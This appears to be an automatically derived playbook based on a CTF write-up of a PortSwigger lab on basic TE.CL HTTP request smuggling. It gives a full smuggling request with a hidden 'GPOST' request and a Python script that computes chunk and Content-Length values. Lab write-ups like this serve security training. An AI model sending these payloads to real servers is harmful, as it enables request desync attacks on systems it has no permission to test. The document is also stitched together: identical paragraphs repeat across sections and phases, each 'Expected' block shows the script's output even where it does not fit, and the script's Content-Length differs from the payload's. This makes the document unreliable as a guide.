# HTTP request smuggling, basic TE.CL vulnerability

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7A6E8C61DF05E0E0`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP request smuggling, basic TE.CL vulnerability! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP request smuggling, basic TE.CL vulnerability! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for HTTP request smuggling, basic TE.CL vulnerability and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, python

## Phases

### exploitation: Exploitation

Home page: Burp Suite HTTP history: We can try to test the web application is vulnerable to HTTP request smuggling. Let's send this request to Burp Suite's Repeater: First, we can try to test TE.CL HTTP request smuggling, which is the front-end server uses Transfer-Encoding header and the back-end server uses Content-Length header. But before we do that, we need to ensure that the "Update Content-Length" option is unchecked, and show non-printable chars: Then, change the request method to POST:

Documented artifact:
POST / HTTP/1.1
Host: 0a7700350455b0c2c1d18a7800ee0090.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

65
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

smuggled=yes
0

**Expected:** ┌[siunam♥earth]-(~/ctf/Portswigger-Labs/HTTP-Request-Smuggling)-[2023.01.27|20:23:55(HKT)]
└> python3 count_bytes.py
[+] Smuggled Content-Length: 20
[+] Chunk length in decimal: 101
[+] Chunk length in hex: 65

### exploitation: Exploitation (command 2)

Home page: Burp Suite HTTP history: We can try to test the web application is vulnerable to HTTP request smuggling. Let's send this request to Burp Suite's Repeater: First, we can try to test TE.CL HTTP request smuggling, which is the front-end server uses Transfer-Encoding header and the back-end server uses Content-Length header. But before we do that, we need to ensure that the "Update Content-Length" option is unchecked, and show non-printable chars: Then, change the request method to POST:

Documented artifact:
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

smuggled=yes
0

**Expected:** ┌[siunam♥earth]-(~/ctf/Portswigger-Labs/HTTP-Request-Smuggling)-[2023.01.27|20:23:55(HKT)]
└> python3 count_bytes.py
[+] Smuggled Content-Length: 20
[+] Chunk length in decimal: 101
[+] Chunk length in hex: 65

### exploitation: Exploitation (command 3)

Home page: Burp Suite HTTP history: We can try to test the web application is vulnerable to HTTP request smuggling. Let's send this request to Burp Suite's Repeater: First, we can try to test TE.CL HTTP request smuggling, which is the front-end server uses Transfer-Encoding header and the back-end server uses Content-Length header. But before we do that, we need to ensure that the "Update Content-Length" option is unchecked, and show non-printable chars: Then, change the request method to POST:

```py
#!/usr/bin/env python3

class Counter:
    def countLength(self, string):
        try:
            print(f'[+] Smuggled Content-Length: {len(string.encode("utf-8"))}')
        except:
            print('[-] Unable to count the smuggled Cotent-Length')

    def countChunkLength(self, string):
        try:
            print(f'[+] Chunk length in decimal: {len(string.encode("utf-8"))}')
            print(f'[+] Chunk length in hex: {hex(len(string.encode("utf-8")))[2:]}')
        except:
            print('[-] Unable to count the chunk length')

def main():
    counter = Counter()

    smuggledContentLengthString = '''\nsmuggled=yes\r\n0\r\n\r\n'''
    counter.countLength(smuggledContentLengthString)

    ChunkLengthString = '''GPOST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 11\r\n\r\nsmuggled=yes'''
    counter.countChunkLength(ChunkLengthString)

if __name__ == '__main__':
    main()
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Portswigger-Labs/HTTP-Request-Smuggling)-[2023.01.27|20:23:55(HKT)]
└> python3 count_bytes.py
[+] Smuggled Content-Length: 20
[+] Chunk length in decimal: 101
[+] Chunk length in hex: 65

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
